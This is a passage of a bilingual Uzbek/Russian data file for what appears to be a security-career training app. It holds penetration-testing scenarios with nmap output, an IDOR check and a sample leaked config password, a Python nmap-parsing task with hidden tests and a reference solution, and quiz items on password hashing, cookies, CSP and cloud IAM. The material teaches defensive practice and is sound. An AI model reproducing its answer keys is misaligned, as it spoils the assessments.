\`\`\`
A → GET /api/invoices?id=2001   (test_user_B ga tegishli)   → 200, toʻliq maʼlumot
docs: id lar 1 dan ~48 000 gacha, ketma-ket
\`\`\``,
            ru: `Результат проверки и документация API:

\`\`\`
A → GET /api/invoices?id=2001   (принадлежит test_user_B)   → 200, полные данные
docs: id от 1 до ~48 000, подряд
\`\`\``,
          },
          consequence: { uz: 'Tasdiqlash notoʻgʻri boʻldi: mijoz yo RoE buzilgani (haqiqiy maʼlumotlar yuklab olingan yoki oʻzgartirilgan), yo isbot yetishmasligi haqida shikoyat qildi. Test bir kunga toʻxtatildi.', ru: 'Подтверждение прошло неправильно: заказчик пожаловался либо на нарушение RoE (реальные данные скачаны или изменены), либо на отсутствие доказательств. Тест остановлен на день.' } },
        { skill: 'web', answer: 2,
          q: { uz: 'Qanday tuzatishni tavsiya qilasiz?', ru: 'Какое исправление порекомендуете?' },
          options: { uz: ['ID larni tasodifiy (UUID) qilish', 'API ni faqat HTTPS orqali ishlatish', 'Server tomonida har soʻrovda obyekt egasi joriy foydalanuvchi ekanini tekshirish', 'Rate limit qoʻyish'], ru: ['Сделать ID случайными (UUID)', 'Работать с API только по HTTPS', 'На сервере проверять в каждом запросе, что владелец объекта - текущий пользователь', 'Добавить rate limit'] },
          why: { uz: 'UUID faqat taxmin qilishni qiyinlashtiradi; sabab - ruxsat tekshiruvi yoʻqligi.', ru: 'UUID лишь усложняет угадывание; причина - отсутствие проверки доступа.' },
          evidence: {
            uz: `Dasturchidan xabar:

> "Rejamiz: ID larni UUID ga almashtiramiz va API ni faqat HTTPS orqali ochamiz. Shu yetarlimi?"`,
            ru: `Сообщение от разработчика:

> «План такой: заменим ID на UUID и откроем API только по HTTPS. Этого хватит?»`,
          },
          consequence: { uz: 'Past jiddiylik tufayli topilma keyingi chorakka qoldirildi. Shu orada qoʻllab-quvvatlash xizmatiga "boshqa odamning hisob-fakturasini koʻryapman" degan shikoyat keldi.', ru: 'Из-за низкой серьёзности находку отложили на следующий квартал. Тем временем в поддержку пришла жалоба: «Я вижу чужой счёт».' } },
      ],
    },
    {
      id: 'pt-s2',
      title: { uz: 'Tashqi perimetr', ru: 'Внешний периметр' },
      context: {
        uz: `Qamrovdagi \`203.0.113.20\` serverini skanerladingiz:

\`\`\`
$ nmap -sV 203.0.113.20
21/tcp   open  ftp     vsftpd 2.3.4  (Anonymous login allowed)
22/tcp   open  ssh     OpenSSH 8.9p1
80/tcp   open  http    nginx 1.24.0
3306/tcp open  mysql   MySQL 5.7.33
\`\`\`

Anonim FTP da \`config.bak\` fayli bor.`,
        ru: `Вы просканировали сервер \`203.0.113.20\` из скоупа:

\`\`\`
$ nmap -sV 203.0.113.20
21/tcp   open  ftp     vsftpd 2.3.4  (Anonymous login allowed)
22/tcp   open  ssh     OpenSSH 8.9p1
80/tcp   open  http    nginx 1.24.0
3306/tcp open  mysql   MySQL 5.7.33
\`\`\`

На анонимном FTP лежит файл \`config.bak\`.`,
      },
      steps: [
        { skill: 'recon', answer: 2,
          q: { uz: 'Qaysi xizmatni birinchi tekshirasiz?', ru: 'Какой сервис проверите первым?' },
          options: { uz: ['SSH - u eng mashhur', 'nginx - u yangi versiya', 'FTP - anonim kirish ochiq va versiya juda eski', 'Hammasini bir vaqtda brute force qilaman'], ru: ['SSH - он самый популярный', 'nginx - свежая версия', 'FTP - открыт анонимный вход и версия очень старая', 'Брутфорс всех сразу'] },
          why: { uz: 'Anonim kirish + eski versiya = eng tez va ehtimoliy kirish nuqtasi.', ru: 'Анонимный вход + старая версия = самая вероятная точка входа.' },
          evidence: null },
        { skill: 'networking', answer: 0,
          q: { uz: 'MySQL 3306 portining internetga ochiqligi nima xavf tugʻdiradi?', ru: 'Чем опасен MySQL 3306, открытый в интернет?' },
          options: { uz: ['Parol tanlash va maʼlumotlar bazasiga toʻgʻridan-toʻgʻri hujum imkoniyati', 'Hech qanday - parol bor', 'Sayt sekinlashadi', 'Faqat DNS ga taʼsir qiladi'], ru: ['Возможен подбор пароля и прямая атака на базу', 'Никакой - там пароль', 'Сайт замедлится', 'Влияет только на DNS'] },
          why: { uz: 'MB faqat ilova serveridan yoki VPN orqali ochiq boʻlishi kerak.', ru: 'БД должна быть доступна только с сервера приложения или через VPN.' },
          evidence: {
            uz: `Anonim FTP ga kirish tasdiqlandi:

\`\`\`
ftp> ls
-rw-r--r--  1 0 0  2381 config.bak
-rw-r--r--  1 0 0   912 readme.txt
\`\`\``,
            ru: `Анонимный вход на FTP подтверждён:

\`\`\`
ftp> ls
-rw-r--r--  1 0 0  2381 config.bak
-rw-r--r--  1 0 0   912 readme.txt
\`\`\``,
          },
          consequence: { uz: 'Notoʻgʻri ustuvorlik vaqtni oldi: SSH ga parol tanlash IPS ni ishga tushirdi va IP ingiz bir soatga bloklandi. Eng oson kirish nuqtasi - anonim FTP - kechikib tekshirildi.', ru: 'Неверный приоритет отнял время: подбор пароля к SSH сработал на IPS, и ваш IP заблокировали на час. Самую простую точку входа - анонимный FTP - проверили с опозданием.' } },
        { skill: 'reporting', answer: 1,
          q: { uz: '`config.bak` ichida MB paroli bor ekan. Toʻgʻri harakat?', ru: 'В `config.bak` оказался пароль от БД. Верное действие?' },
          options: { uz: ['Darhol MB ga kirib, hamma jadvallarni yuklab olaman', 'Topilmani dalil bilan qayd qilaman, RoE ga koʻra harakat qilaman va kritik boʻlgani uchun mijozga darhol xabar beraman', 'Parolni oʻzgartirib qoʻyaman', 'Faylni oʻchirib tashlayman'], ru: ['Сразу войду в БД и выгружу все таблицы', 'Зафиксирую находку с доказательством, действую по RoE и сразу сообщаю заказчику, так как это критично', 'Сменю пароль', 'Удалю файл'] },
          why: { uz: 'Kritik topilmalar odatda darhol xabar qilinadi; tizimni oʻzgartirish pentester vazifasi emas.', ru: 'О критичных находках обычно сообщают сразу; менять систему - не задача пентестера.' },
          evidence: {
            uz: `\`config.bak\` ichidan:

\`\`\`
[database]
host     = 127.0.0.1
user     = app
password = Winter2023!
\`\`\``,
            ru: `Из \`config.bak\`:

\`\`\`
[database]
host     = 127.0.0.1
user     = app
password = Winter2023!
\`\`\``,
          },
          consequence: { uz: 'Siz 3306 ni xavfsiz deb hisobladingiz. Lekin mijoz loglarida boshqa IP lardan shu portga kuniga minglab parol tanlash urinishi bor - bu ochiq port allaqachon nishonda.', ru: 'Вы сочли 3306 безопасным. Но в логах заказчика - тысячи попыток подбора пароля к этому порту в день с других IP: открытый порт уже под атакой.' } },
        { skill: 'reporting', answer: 3,
          q: { uz: 'Hisobotdagi tavsiyalardan qaysi biri eng toʻliq?', ru: 'Какая рекомендация в отчёте самая полная?' },
          options: { uz: ['"Serverni xavfsizroq qiling"', '"FTP ni oʻchiring"', '"Firewall oʻrnating"', '"Anonim FTP ni oʻchiring, vsftpd ni yangilang, MB parolini almashtiring, 3306 ni faqat ilova serveriga oching"'], ru: ['«Сделайте сервер безопаснее»', '«Отключите FTP»', '«Поставьте фаервол»', '«Отключите анонимный FTP, обновите vsftpd, смените пароль БД, откройте 3306 только для сервера приложения»'] },
          why: { uz: 'Tavsiya aniq, bajariladigan va har bir sababni yopadigan boʻlishi kerak.', ru: 'Рекомендация должна быть конкретной, выполнимой и закрывать каждую причину.' },
          evidence: {
            uz: `Mijoz CISO sidan xabar:

> "Rahmat, darhol koʻrib chiqdik. Hisobotda aniq tuzatishlar roʻyxati kerak - jamoa uni bitta sprintda bajaradi."`,
            ru: `Сообщение от CISO заказчика:

> «Спасибо, сразу посмотрели. В отчёте нужен чёткий список исправлений - команда сделает его за один спринт».`,
          },
          consequence: { uz: 'Notoʻgʻri harakat oqibati: MB dan yuklab olish, parolni yoki faylni oʻzgartirish RoE dan tashqarida edi - ishlab turgan ilova uzildi, mijoz testni toʻxtatib, tushuntirish soʻradi.', ru: 'Последствия неверного шага: выгрузка БД, смена пароля или удаление файла вышли за рамки RoE - работающее приложение упало, заказчик остановил тест и потребовал объяснений.' } },
      ],
    },
  ],
  task: {
    slug: 'pt-plaintext-services',
    entry: 'solve',
    title: { uz: 'Shifrlanmagan xizmatlar', ru: 'Нешифрованные сервисы' },
    statement: {
      uz: `\`solve(lines)\` funksiyasini yozing. Har bir qator nmap natijasi: \`"<port>/<proto> <holat> <xizmat>"\`, masalan \`"21/tcp open ftp"\`.

Holati \`open\` boʻlgan va xizmati maʼlumotni **ochiq matnda** uzatadiganlar (\`ftp\`, \`telnet\`, \`http\`, \`pop3\`, \`imap\`) portlari roʻyxatini **son sifatida**, oʻsish tartibida qaytaring. Takrorlangan portni bir marta qaytaring.`,
      ru: `Напишите функцию \`solve(lines)\`. Каждая строка - результат nmap: \`"<порт>/<протокол> <состояние> <сервис>"\`, например \`"21/tcp open ftp"\`.

Верните **числами**, по возрастанию, порты в состоянии \`open\`, чей сервис передаёт данные **открытым текстом** (\`ftp\`, \`telnet\`, \`http\`, \`pop3\`, \`imap\`). Повторяющийся порт верните один раз.`,
    },
    constraints: { uz: '`0 ≤ len(lines) ≤ 1000`; qatorlar toʻgʻri formatda.', ru: '`0 ≤ len(lines) ≤ 1000`; строки в правильном формате.' },
    starter: 'def solve(lines):\n    pass',
    reference: `def solve(lines):
    plain = {'ftp', 'telnet', 'http', 'pop3', 'imap'}
    found = set()
    for line in lines:
        parts = line.split()
        if len(parts) < 3:
            continue
        port, state, service = parts[0], parts[1], parts[2]
        if state == 'open' and service in plain:
            found.add(int(port.split('/')[0]))
    return sorted(found)`,
    tests: [
      { args: [['21/tcp open ftp', '22/tcp open ssh', '80/tcp open http', '443/tcp open https']], expected: [21, 80], hidden: false },
      { args: [[]], expected: [], hidden: false },
      { args: [['23/tcp filtered telnet', '110/tcp open pop3', '143/tcp closed imap']], expected: [110], hidden: true },
      { args: [['8080/tcp open http', '80/tcp open http', '8080/tcp open http']], expected: [80, 8080], hidden: true },
      { args: [['3306/tcp open mysql', '445/tcp open microsoft-ds']], expected: [], hidden: true },
      { args: [['993/tcp open imaps', '143/tcp open imap', '23/tcp open telnet']], expected: [23, 143], hidden: true },
    ],
  },
};

/* ── Security engineer ──────────────────────────────────────────────────── */
const SECENG = {
  slug: 'security-engineer',
  icon: 'key',
  level: 'middle',
  needs_review: true,
  title: { uz: 'Xavfsizlik muhandisi', ru: 'Инженер по безопасности' },
  summary: {
    uz: 'Xavfsiz arxitektura, parol va sessiyalar, HTTP himoyasi va bulutdagi sirlar bilan ishlash.',
    ru: 'Безопасная архитектура, пароли и сессии, защита HTTP и работа с секретами в облаке.',
  },
  skills: ['web', 'crypto', 'auth', 'cloud', 'hardening', 'python'],
  brief: [
    {
      title: { uz: 'Xavfsiz loyihalash tamoyillari', ru: 'Принципы безопасного проектирования' },
      body: {
        uz: `- **Eng kam imtiyoz** - har bir xizmat va odam faqat oʻz ishiga kerakli huquqqa ega.
- **Chuqur himoya (defense in depth)** - bitta himoya buzilsa, keyingisi ishlaydi: WAF + parametrlangan soʻrov + MB foydalanuvchisining cheklangan huquqi.
- **Xavfsiz standart** - yangi resurs yopiq holda yaratiladi; ochish - ongli qaror.
- **Tahdidlarni modellashtirish** - qurishdan oldin "nima notoʻgʻri ketishi mumkin?" deb soʻrang. **STRIDE**: Spoofing (soxtalashtirish), Tampering (oʻzgartirish), Repudiation (inkor), Information disclosure (oshkor qilish), Denial of service, Elevation of privilege.

Muhandis "xavfsizmi?" deb emas, "qaysi xavfni qabul qilyapmiz va nima uchun?" deb soʻraydi.`,
        ru: `- **Минимальные привилегии** - каждый сервис и человек имеет только нужные для работы права.
- **Эшелонированная защита** - если пала одна защита, работает следующая: WAF + параметризованный запрос + ограниченные права пользователя БД.
- **Безопасность по умолчанию** - новый ресурс создаётся закрытым; открыть - осознанное решение.
- **Моделирование угроз** - до разработки спросите «что может пойти не так?». **STRIDE**: Spoofing (подмена), Tampering (изменение), Repudiation (отказ от действий), Information disclosure (раскрытие), Denial of service, Elevation of privilege.

Инженер спрашивает не «безопасно ли?», а «какой риск мы принимаем и почему?».`,
      },
    },
    {
      title: { uz: 'Parollar va sessiyalar', ru: 'Пароли и сессии' },
      body: {
        uz: `**Parollar** hech qachon shifrlanmaydi va oddiy xesh (MD5, SHA-256) bilan saqlanmaydi. Toʻgʻri yoʻl - **sekin, tuzli** xesh: **bcrypt**, **scrypt** yoki **Argon2id**.

- **Tuz (salt)** - har bir foydalanuvchiga tasodifiy qiymat; bir xil parollar har xil xesh beradi va oldindan hisoblangan jadvallar (rainbow tables) ishlamaydi.
- **Sekinlik** - bitta tekshiruv ~100 ms; foydalanuvchi sezmaydi, lekin milliardlab tanlash amalga oshmaydi.

**Sessiya** cookiesi uchun bayroqlar:

| Bayroq | Nima beradi |
|---|---|
| \`HttpOnly\` | JavaScript cookie ni oʻqiy olmaydi - XSS token oʻgʻirlay olmaydi |
| \`Secure\` | Faqat HTTPS orqali yuboriladi |
| \`SameSite=Lax/Strict\` | Begona saytdan yuborilgan soʻrovlarda cookie ketmaydi - CSRF ga qarshi |

Tokenni \`localStorage\` da saqlash XSS paytida uni toʻliq oshkor qiladi.`,
        ru: `**Пароли** никогда не шифруют и не хранят простым хешем (MD5, SHA-256). Правильно - **медленный хеш с солью**: **bcrypt**, **scrypt** или **Argon2id**.

- **Соль** - случайное значение для каждого пользователя; одинаковые пароли дают разные хеши, а заранее посчитанные таблицы (rainbow tables) не работают.
- **Медленность** - одна проверка ~100 мс; пользователь не заметит, а перебор миллиардов станет невозможен.

Флаги для **cookie сессии**:

| Флаг | Что даёт |
|---|---|
| \`HttpOnly\` | JavaScript не читает cookie - XSS не украдёт токен |
| \`Secure\` | Отправляется только по HTTPS |
| \`SameSite=Lax/Strict\` | Cookie не уходит в запросах с чужих сайтов - защита от CSRF |

Хранение токена в \`localStorage\` полностью раскрывает его при XSS.`,
      },
    },
    {
      title: { uz: 'HTTP xavfsizlik sarlavhalari', ru: 'Заголовки безопасности HTTP' },
      body: {
        uz: `Brauzerga "bu sahifani qanday himoya qil" deb aytadigan sarlavhalar:

- **Strict-Transport-Security (HSTS)** - brauzer saytga faqat HTTPS orqali kiradi, SSL-stripping hujumini yopadi.
- **Content-Security-Policy (CSP)** - qaysi manbadan skript yuklash mumkinligini belgilaydi; XSS ning eng kuchli qoʻshimcha himoyasi.
- **X-Content-Type-Options: nosniff** - brauzer fayl turini "taxmin qilmaydi".
- **X-Frame-Options / frame-ancestors** - sahifani begona \`iframe\` ga joylashni taqiqlaydi (clickjacking).

Sarlavhalar kodni tuzatishning oʻrnini bosmaydi - ular xato qolib ketganda zararni kamaytiradi.`,
        ru: `Заголовки, которые говорят браузеру, «как защищать страницу»:

- **Strict-Transport-Security (HSTS)** - браузер ходит на сайт только по HTTPS, закрывает атаку SSL-stripping.
- **Content-Security-Policy (CSP)** - откуда можно загружать скрипты; самая сильная дополнительная защита от XSS.
- **X-Content-Type-Options: nosniff** - браузер не «угадывает» тип файла.
- **X-Frame-Options / frame-ancestors** - запрещает вставлять страницу в чужой \`iframe\` (clickjacking).

Заголовки не заменяют исправление кода - они уменьшают ущерб, если ошибка осталась.`,
      },
    },
    {
      title: { uz: 'Bulut va sirlar', ru: 'Облако и секреты' },
      body: {
        uz: `**Umumiy masʼuliyat modeli**: provayder bulutning *oʻzi* uchun javob beradi (maʼlumot markazlari, gipervizor), mijoz esa bulutdagi *narsalar* uchun: IAM sozlamalari, ochiq bucketlar, VM dagi OT yangilanishlari, tarmoq qoidalari.

Sirlar (API kalitlar, parollar) bilan ishlash qoidalari:

1. Sir hech qachon kodda yoki git da saqlanmaydi - **secrets manager** yoki muhit oʻzgaruvchilari.
2. Sir git ga tushib qolsa - **darhol bekor qiling (rotate)**. Commitni oʻchirish yetmaydi: tarix nusxalangan boʻlishi mumkin, botlar ochiq repolarni soniyalar ichida skanerlaydi.
3. Keyin audit loglarini (masalan, CloudTrail) tekshiring: kalit bilan nima qilingan.
4. Takrorlanmasligi uchun: pre-commit va CI da **secret scanning**.

IAM siyosatlarida \`"Action": "*"\` va \`"Resource": "*"\` - qizil bayroq.`,
        ru: `**Модель разделённой ответственности**: провайдер отвечает за *само* облако (дата-центры, гипервизор), клиент - за то, что *в* облаке: настройки IAM, открытые бакеты, обновления ОС на ВМ, сетевые правила.

Правила работы с секретами (API-ключи, пароли):

1. Секрет никогда не хранится в коде или git - только **secrets manager** или переменные окружения.
2. Если секрет попал в git - **немедленно отзовите (ротируйте)** его. Удаления коммита мало: история могла быть скопирована, боты сканируют публичные репо за секунды.
3. Затем проверьте журналы аудита (например, CloudTrail): что делали этим ключом.
4. Чтобы не повторилось: **secret scanning** в pre-commit и CI.

В IAM-политиках \`"Action": "*"\` и \`"Resource": "*"\` - красный флаг.`,
      },
    },
  ],
  concepts: [
    { id: 'se-c1', skill: 'crypto', level: 1, answer: 2,
      q: { uz: 'Foydalanuvchi parollarini qanday saqlash kerak?', ru: 'Как правильно хранить пароли пользователей?' },
      options: { uz: ['AES bilan shifrlab', 'SHA-256 xeshi sifatida', 'bcrypt yoki Argon2 kabi sekin, tuzli xesh bilan', 'Base64 da'], ru: ['Зашифровать AES', 'Как хеш SHA-256', 'Медленным хешем с солью: bcrypt или Argon2', 'В Base64'] },
      why: { uz: 'Shifrni ochish mumkin, SHA-256 juda tez - GPU sekundiga milliardlab tanlaydi.', ru: 'Шифр можно расшифровать, SHA-256 слишком быстрый - GPU перебирает миллиарды в секунду.' },
      probe: { answer: 1,
        q: { uz: 'Nega bcrypt ning "sekinligi" kamchilik emas, balki afzallik?', ru: 'Почему «медленность» bcrypt - не недостаток, а преимущество?' },
        options: { uz: ['Sekinlik server yuklamasini kamaytiradi', 'Foydalanuvchi 100 ms ni sezmaydi, lekin oqib chiqqan bazani tanlash milliardlab marta sekinlashadi; ish omili (cost) vaqt oʻtishi bilan oshiriladi', 'Sekin xesh qisqaroq boʻladi', 'Sekinlik faqat testlar uchun kerak'], ru: ['Медленность снижает нагрузку на сервер', 'Пользователь не заметит 100 мс, а перебор утёкшей базы замедлится в миллиарды раз; параметр cost со временем повышают', 'Медленный хеш короче', 'Медленность нужна только для тестов'] },
        why: { uz: 'Hujumchi har bir taxmin uchun xuddi shu vaqtni sarflaydi. Cost apparat tezlashgan sari oshirib boriladi.', ru: 'Атакующий тратит то же время на каждую догадку. Cost повышают по мере роста мощности железа.' } } },
    { id: 'se-c2', skill: 'auth', level: 2, answer: 0,
      q: { uz: 'Cookie dagi `HttpOnly` bayrogʻi nimadan himoya qiladi?', ru: 'От чего защищает флаг `HttpOnly` у cookie?' },
      options: { uz: ['XSS orqali JavaScript cookie ni oʻqib olishidan', 'Tarmoqda ushlab olinishidan', 'CSRF dan toʻliq', 'Cookie muddati tugashidan'], ru: ['От чтения cookie JavaScript-ом при XSS', 'От перехвата в сети', 'Полностью от CSRF', 'От истечения срока cookie'] },
      why: { uz: 'Tarmoqdan himoya - `Secure` (HTTPS), CSRF ga qarshi - `SameSite`.', ru: 'От сети защищает `Secure` (HTTPS), от CSRF - `SameSite`.' },
      probe: { answer: 0,
        q: { uz: 'Cookie da HttpOnly bor, lekin saytda XSS topildi. Hujumchi baribir nima qila oladi?', ru: 'У cookie есть HttpOnly, но на сайте нашли XSS. Что атакующий всё равно может сделать?' },
        options: { uz: ['Cookie ni oʻqiy olmaydi, lekin foydalanuvchi brauzeridan uning nomidan soʻrov yubora oladi (cookie avtomatik qoʻshiladi) va sahifadagi maʼlumotlarni oʻqiydi', 'Hech narsa - HttpOnly XSS ni toʻliq bloklaydi', 'Faqat sahifa rangini oʻzgartira oladi', 'Serverga root huquqi bilan kiradi'], ru: ['Прочитать cookie не сможет, но может слать запросы от имени пользователя прямо из его браузера (cookie подставится сам) и читать данные на странице', 'Ничего - HttpOnly полностью блокирует XSS', 'Только поменять цвет страницы', 'Войти на сервер с правами root'] },
        why: { uz: 'HttpOnly oʻgʻirlashni toʻxtatadi, ekspluatatsiyani emas. XSS ning oʻzini tuzatish kerak.', ru: 'HttpOnly останавливает кражу, а не эксплуатацию. Исправлять надо саму XSS.' } } },
    { id: 'se-c3', skill: 'hardening', level: 1, answer: 1,
      q: { uz: 'HSTS sarlavhasi nima qiladi?', ru: 'Что делает заголовок HSTS?' },
      options: { uz: ['Skriptlarni bloklaydi', 'Brauzerni saytga faqat HTTPS orqali ulanishga majbur qiladi', 'Parollarni xeshlaydi', 'Iframe ni taqiqlaydi'], ru: ['Блокирует скрипты', 'Заставляет браузер подключаться к сайту только по HTTPS', 'Хеширует пароли', 'Запрещает iframe'] },
      why: { uz: 'HTTP ga tushirish (SSL-stripping) hujumini yopadi.', ru: 'Закрывает атаку понижения до HTTP (SSL-stripping).' },
      probe: { answer: 2,
        q: { uz: 'Foydalanuvchi saytga birinchi marta HTTP orqali kirmoqda. HSTS sarlavhasi uni himoya qiladimi?', ru: 'Пользователь впервые заходит на сайт по HTTP. Защитит ли его заголовок HSTS?' },
        options: { uz: ['Ha, har doim himoya qiladi', 'HSTS faqat mobil brauzerlarda ishlaydi', 'Yoʻq: brauzer sarlavhani birinchi HTTPS javobidan keyin eslab qoladi; eng birinchi kirishni HSTS preload roʻyxati himoya qiladi', 'Ha, agar sertifikat qimmat boʻlsa'], ru: ['Да, всегда', 'HSTS работает только в мобильных браузерах', 'Нет: браузер запоминает заголовок после первого HTTPS-ответа; самый первый визит защищает список HSTS preload', 'Да, если сертификат дорогой'] },
        why: { uz: 'Bu "birinchi kirish muammosi" (TOFU). Preload roʻyxati brauzerga oldindan oʻrnatilgan.', ru: 'Это «проблема первого визита» (TOFU). Список preload встроен в браузер заранее.' } } },
    { id: 'se-c4', skill: 'cloud', level: 2, answer: 3,
      q: { uz: 'IaaS da (masalan, EC2) VM operatsion tizimini kim yangilaydi?', ru: 'Кто обновляет ОС виртуальной машины в IaaS (например, EC2)?' },
      options: { uz: ['Bulut provayderi', 'Hech kim, yangilanish kerak emas', 'Gipervizor avtomatik', 'Mijoz'], ru: ['Облачный провайдер', 'Никто, обновлять не нужно', 'Гипервизор автоматически', 'Клиент'] },
      why: { uz: 'IaaS da VM ichidagi hamma narsa - mijoz masʼuliyati.', ru: 'В IaaS всё внутри ВМ - ответственность клиента.' },
      probe: { answer: 3,
        q: { uz: 'Endi xuddi shu ilova serverless funksiyaga (masalan, Lambda) koʻchirildi. Mijoz masʼuliyatida nima qoladi?', ru: 'Теперь то же приложение перенесли в serverless-функцию (например, Lambda). Что остаётся на клиенте?' },
        options: { uz: ['Hech narsa - hammasi provayderda', 'OT yangilanishlari, xuddi VM dagidek', 'Maʼlumot markazining jismoniy xavfsizligi', 'Ilova kodi va kutubxonalari, funksiyaning IAM huquqlari, sirlar va kiruvchi maʼlumotni tekshirish'], ru: ['Ничего - всё на провайдере', 'Обновления ОС, как на ВМ', 'Физическая безопасность дата-центра', 'Код приложения и библиотеки, IAM-права функции, секреты и проверка входных данных'] },
        why: { uz: 'Abstraksiya oshgan sari provayder koʻproq ishni oladi, lekin kod, maʼlumot va huquqlar doim mijozda qoladi.', ru: 'Чем выше абстракция, тем больше берёт провайдер, но код, данные и права всегда остаются на клиенте.' } } },
    { id: 'se-c5', skill: 'cloud', level: 2, answer: 0,
      q: { uz: 'API kaliti ochiq GitHub repoga tushib qoldi. Birinchi qadam?', ru: 'API-ключ попал в публичный репозиторий GitHub. Первый шаг?' },
      options: { uz: ['Kalitni darhol bekor qilish va yangisini berish', 'Commitni oʻchirish', 'Repoini private qilish', 'Kutish - hech kim sezmaydi'], ru: ['Немедленно отозвать ключ и выпустить новый', 'Удалить коммит', 'Сделать репозиторий приватным', 'Подождать - никто не заметит'] },
      why: { uz: 'Botlar ochiq repolarni soniyalar ichida skanerlaydi; kalit allaqachon nusxalangan deb hisoblang.', ru: 'Боты сканируют публичные репо за секунды; считайте, что ключ уже скопирован.' },
      probe: { answer: 1,
        q: { uz: 'Nega commitni oʻchirib, `git push --force` qilish yetarli emas?', ru: 'Почему недостаточно удалить коммит и сделать `git push --force`?' },
        options: { uz: ['Yetarli - tarix qayta yozildi', 'Kalit allaqachon nusxalangan boʻlishi mumkin (forklar, klonlar, skaner botlar), eski commitlar keshlarda qolishi mumkin; kalit ishlab turar ekan, xavf bor', 'force push taqiqlangan', 'Commit oʻchirilsa, kalit avtomatik bekor boʻladi'], ru: ['Достаточно - история переписана', 'Ключ мог быть уже скопирован (форки, клоны, боты-сканеры), а старые коммиты могут оставаться в кешах; пока ключ активен, риск есть', 'force push запрещён', 'При удалении коммита ключ отзывается автоматически'] },
        why: { uz: 'Sir oqishini qaytarib boʻlmaydi - faqat sirning oʻzini yaroqsiz qilish mumkin.', ru: 'Утечку не отменить - можно только сделать сам секрет недействительным.' } } },
    { id: 'se-c6', skill: 'web', level: 1, answer: 2,
      q: { uz: 'Content-Security-Policy asosan qaysi hujumga qarshi?', ru: 'От какой атаки в первую очередь защищает Content-Security-Policy?' },
      options: { uz: ['SQL injection', 'Brute force', 'XSS', 'DDoS'], ru: ['SQL injection', 'Brute force', 'XSS', 'DDoS'] },
      why: { uz: 'CSP ruxsat etilmagan manbadan skript bajarilishini toʻxtatadi.', ru: 'CSP не даёт выполнять скрипты из неразрешённых источников.' },
      probe: { answer: 0,
        q: { uz: "CSP: `script-src 'self' 'unsafe-inline'`. Bu siyosat XSS dan qanchalik himoya qiladi?", ru: "CSP: `script-src 'self' 'unsafe-inline'`. Насколько эта политика защищает от XSS?" },
        options: { uz: ['Deyarli himoya qilmaydi: `unsafe-inline` sahifaga kiritilgan inline skriptlarga ruxsat beradi - XSS aynan shunday ishlaydi; nonce yoki hash kerak', 'Toʻliq himoya qiladi', 'Faqat rasmlarni bloklaydi', 'Faqat tashqi saytlardagi skriptlarga ruxsat beradi'], ru: ['Почти не защищает: `unsafe-inline` разрешает встроенные скрипты - именно так работает XSS; нужны nonce или hash', 'Защищает полностью', 'Блокирует только картинки', 'Разрешает только скрипты с внешних сайтов'] },
        why: { uz: 'Kuchli CSP har bir skriptga tasodifiy nonce beradi; hujumchi uni oldindan bila olmaydi.', ru: 'Сильная CSP даёт каждому скрипту случайный nonce; атакующий не знает его заранее.' } } },
    { id: 'se-c7', skill: 'cloud', level: 2, answer: 1,
      q: { uz: 'Qaysi IAM siyosati "eng kam imtiyoz" ga mos?', ru: 'Какая IAM-политика соответствует «минимальным привилегиям»?' },
      options: { uz: ['`s3:*` hamma bucketlarga', 'Faqat `s3:GetObject` bitta `reports` bucketiga', '`AdministratorAccess` - qulay', '`*:*` vaqtincha'], ru: ['`s3:*` на все бакеты', 'Только `s3:GetObject` на один бакет `reports`', '`AdministratorAccess` - удобно', '`*:*` временно'] },
      why: { uz: 'Faqat kerakli amal, faqat kerakli resurs.', ru: 'Только нужное действие, только на нужный ресурс.' },
      probe: { answer: 2,
        q: { uz: 'Jamoa: "Vaqtincha `*:*` beramiz, keyin toraytiramiz". Asosiy xavf nima?', ru: 'Команда: «Временно дадим `*:*`, потом сузим». Главный риск?' },
        options: { uz: ['Hech qanday - axir vaqtincha', 'Faqat hisob-kitob oshadi', 'Vaqtinchalik huquqlar odatda qolib ketadi; kalit oqsa yoki xizmat buzilsa, hujumchi butun akkauntni boshqaradi (blast radius)', 'Bulut bunday siyosatni qabul qilmaydi'], ru: ['Никакого - ведь временно', 'Только вырастет счёт', 'Временные права обычно остаются; если ключ утечёт или сервис взломают, атакующий управляет всем аккаунтом (blast radius)', 'Облако не примет такую политику'] },
        why: { uz: 'Huquqlarni boshidanoq toraytiring - foydalanish loglari (masalan, IAM Access Analyzer) qaysi amallar kerakligini koʻrsatadi.', ru: 'Сужайте права с самого начала - журналы использования (например, IAM Access Analyzer) покажут, какие действия нужны.' } } },
    { id: 'se-c8', skill: 'crypto', level: 2, answer: 3,
      q: { uz: 'Parol xeshidagi "tuz" (salt) nima uchun kerak?', ru: 'Зачем нужна «соль» в хеше пароля?' },
      options: { uz: ['Xeshni qisqartirish uchun', 'Parolni keyin ochish uchun', 'Xeshlashni tezlashtirish uchun', 'Bir xil parollar har xil xesh berishi va rainbow table ishlamasligi uchun'], ru: ['Чтобы укоротить хеш', 'Чтобы потом расшифровать пароль', 'Чтобы ускорить хеширование', 'Чтобы одинаковые пароли давали разные хеши и rainbow tables не работали'] },
      why: { uz: 'Tuz sir emas - u xesh yonida saqlanadi; uning vazifasi - noyoblik.', ru: 'Соль не секрет - её хранят рядом с хешем; её задача - уникальность.' },
      probe: { answer: 3,
        q: { uz: 'Tuz xesh yonida ochiq saqlanadi. Unda u qanday himoya beradi?', ru: 'Соль хранится рядом с хешем в открытую. Как же она защищает?' },
        options: { uz: ['Hech qanday - tuz sir boʻlishi kerak', 'Tuz parolni shifrlaydi', 'Tuz xeshni qisqartiradi va tezlashtiradi', 'Hujumchi har bir foydalanuvchini alohida buzishga majbur: bitta tayyor jadval yoki bitta hisob-kitob bilan hamma xeshni birdan ochib boʻlmaydi'], ru: ['Никак - соль должна быть секретной', 'Соль шифрует пароль', 'Соль укорачивает и ускоряет хеш', 'Атакующему приходится взламывать каждого пользователя отдельно: одной готовой таблицей или одним расчётом все хеши разом не вскрыть'] },
        why: { uz: 'Tuz sir boʻlmasa ham, ommaviy hujumni har bir foydalanuvchi uchun alohida ishga aylantiradi. Maxfiy qoʻshimcha qiymat - "pepper" - boshqa narsa.', ru: 'Даже открытая соль превращает массовую атаку в отдельную работу на каждого пользователя. Секретная добавка - «перец» (pepper) - это другое.' } } },
    { id: 'se-c9', skill: 'web', level: 2, answer: 0,
      q: { uz: 'CSRF ga qarshi samarali himoya?', ru: 'Эффективная защита от CSRF?' },
